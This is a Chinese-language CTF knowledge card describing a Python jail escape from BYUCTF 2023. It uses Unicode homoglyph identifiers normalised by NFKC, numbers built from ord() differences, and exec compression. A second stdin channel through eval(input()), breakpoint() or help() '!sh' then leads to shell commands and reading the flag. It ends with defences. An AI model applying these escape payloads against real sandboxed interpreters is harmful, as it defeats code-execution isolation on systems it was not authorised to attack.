---
id: binary-pwn-sandbox-escape-python-length-charset-unicode-ord-input
title: a-z0-9 剥离 + 130 字符长度限制的 pyjail：Unicode 同形标识符 + ord 差值造字节 + exec 压缩，再用 eval(input())/help 二次输入通道绕过
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-length-charset-unicode-ord-second-input
aliases:
- BYUCTF 2023 jail a-z0-9
- a-z0-9 pyjail
- 130 长度限制 pyjail
- ord 差值造字符
- Unicode 同形字绕过
- eval(input()) 二次输入
- help !sh
tags:
- python
- pyjail
- sandbox-escape
- unicode
- nfkc
- length-limit
- input
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T22:45:16+08:00'
  notes: 已对照原文核对；BYUCTF2023 过滤器、ord('ō')-ord('ç') 等差值表、exec 别名压缩、eval(input())/sys.stdin/breakpoint/help 二次通道均一致；原文首行 payload 中 Unicode 字符在摘录中丢失只剩“()”，按技术语义应为同形编码的 eval(input())（否则只返回值不执行），卡内还原合理；Pdb/help 有截图佐证
---

## 一句话结论

当 pyjail 对输入做 `.lower()` 后剥掉所有 `[a-z0-9]` 再截断 130 字符时，可以直接用 Unicode 同形标识符（Python 解析前按 NFKC 规范化回 ASCII 名字）绕过字母数字过滤，用 `ord('ō')-ord('ç')` 这类非 ASCII 字符差值构造数字/字节，再用 `exec` 压缩别名长度；若标准输入仍可读，最短的 `eval(input())` 就能打开第二条输入流，把任意 payload 绕过长度与字符集限制送进解释器（`sys.stdin.read/readline/readlines`、`breakpoint()` 进 Pdb、`help()` 内 `!sh` 同理）。

## 原理

- **过滤器只认识 ASCII**：`re.sub(r'[a-z0-9]','', input(...).lower())[:130]` 在字符串层面删掉 ASCII 字母数字并对长度截断；但 Python 3 的标识符允许非 ASCII 字符，且词法分析前会对标识符做 NFKC 规范化——全角/同形字母（如全角 `ｏｐｅｎ`）在过滤时不是 `[a-z0-9]`，进入解析器后却被还原成 `open`。同理 `＿`（U+FF3F）可替代 `_`（注意标识符首字符不能用全角下划线，否则 `SyntaxError`）。
- **数字也可由字符构造**：数字 0-9 被过滤后，用 `ord('ō') - ord('ç')` 等非 ASCII 字符的码点差值生成任意整数（如 102=`ord('ō')-ord('ç')`），再喂给 `bytes([...])` 得到 `b'flag.txt'`，避免在源码中出现数字与引号。
- **length 压榨**：直接把一长串 `ord(...)-ord(...)` 写进 payload 会超过 130 字符，因此先用 `exec("a=ord;b=a('ō');print(open(bytes([b-a('ç'),...])).read())")` 的压缩形式（别名 ord、公共项提取），或先构造更短表达式；外层同样要用同形字符编码。
- **二次输入通道**：题目通过 `input("code > ")` 读代码、`eval` 执行，标准输入没有关闭。提交一个 `eval(input())`（同形字符编码）后，eval 会再次调用 input() 读取第二行，把第二行的任意表达式求值——字符过滤与长度限制只作用于第一行。`sys.stdin.read()/readline()/readlines()[0]` 是同类二次读取；`breakpoint()` 进 Pdb、`help()` 进帮助系统后 `!sh` 都是可交互执行任意命令的次级通道。
- **为什么成立**：过滤发生在“源码字符串 → 解析器”之间，而 Unicode 规范化发生在解析器内部；长度限制只覆盖一次提交，而解释器仍持有可读的 stdin 与可交互的内建函数。

## 触发条件

- pyjail 对提交源码做 ASCII 字符黑名单/剥离与长度截断，但执行环境是完整 CPython（支持 Unicode 标识符、builtins 可用或可恢复）。
- 或执行方式为 `eval(input(...))`、`exec(input(...))` 等交互式读取，stdin 未关闭。
- 目标 Python 版本支持所用同形字符的 NFKC 规范化（3.x 均可）。

## 利用步骤

1. 确认过滤规则（是否 lower、剥哪些字符、长度上限）与执行方式（eval/exec、是否可再次 input）。
2. 选同形 Unicode 字符替换目标标识符（`open`、`bytes`、`print`、`exec` 等），必要时用 shapecatcher 类站点找视觉相似字符。
3. 用 `ord(非ASCII字符)-ord(非ASCII字符)` 构造所需数字，`bytes([...])` 拼出文件名；避免触发 `lower()` 变化的字符（必要时选码点更大的字符测试）。
4. 超出长度时用 exec 压缩常见子表达式（别名 ord、复用差值），或直接改用第 5 步的二次输入。
5. 二次输入：第一行提交同形编码的 `eval(input())`，第二行输入任意 payload（如 `__import__('os').system('cat /flag')`）。
6. 备选二次通道：`breakpoint()` 进 Pdb 后执行 `__import__('os').system('sh')`；`help()` → `os` → `!sh` 拿 shell。

## PoC

```python
# 题目：eval((__import__("re").sub(r'[a-z0-9]','',input("code > ").lower()))[:130])
# 目标：print(open(bytes([102,108,97,103,46,116,120,116])).read())
# 数字用 ord 差值（示例），标识符用全角/同形字符，整体再由这些字符替换得到：
print(open(bytes([ord('ō')-ord('ç'), ord('ō')-ord('á'), ...])).read())

# 压缩版（外层同样做同形编码）：
exec("a=ord;b=a('ō');print(open(bytes([b-a('ç'),b-a('á'),b-a('ì'),b-a('æ'),b-a('ğ'),b-a('Ù'),b-a('Õ'),b-a('Ù')])).read())")

# 二次输入绕过全部过滤：
# 第一行（同形编码）： eval(input())
# 第二行：            __import__('os').system('cat /flag')
```

Pdb / help 通道（原文截图）：

```
>>> breakpoint()
(Pdb) __import__('os').system('sh')
$ ls
a-z0-9.py  exp2.py  exp.py  flag.txt

>>> help()
help> os
!sh
$ ls
```

## 变体与关联

- 与库内 `binary-pwn-sandbox-escape-python-eval-filter-bypass`（NFKC + exec/compile/海象）相比，本篇重点是 **ASCII 字符剥离 + 长度截断 + ord 造数 + 二次输入** 的组合。
- 与 `binary-pwn-sandbox-escape-python-recursive-input-length-limit-bypass` 同为“用 stdin 分阶段绕过长度”，该卡走递归 `input()` 改写 globals 长度上限，本篇是单次 `eval(input())` 直接执行第二行。
- `breakpoint()` 进 Pdb 已有 `binary-pwn-sandbox-escape-python-jail-breakpoint-pdb` 专卡；`help()` 的 `!sh` 是本篇补充的同类交互通道。

## 检测与防御

- 沙箱输入先做 Unicode NFKC 规范化再过滤，并限制为 ASCII 白名单；长度限制按规范化后的源码计算。
- 执行用户代码前关闭/重定向 stdin（或一次性读取全部输入），避免二次 `input()`/`sys.stdin` 读取；禁用 `breakpoint`、`help`、`pydoc`、`pdb` 等交互入口。
- 真正的隔离依赖进程级沙箱与文件系统/网络隔离，字符过滤只能作为表层防御。
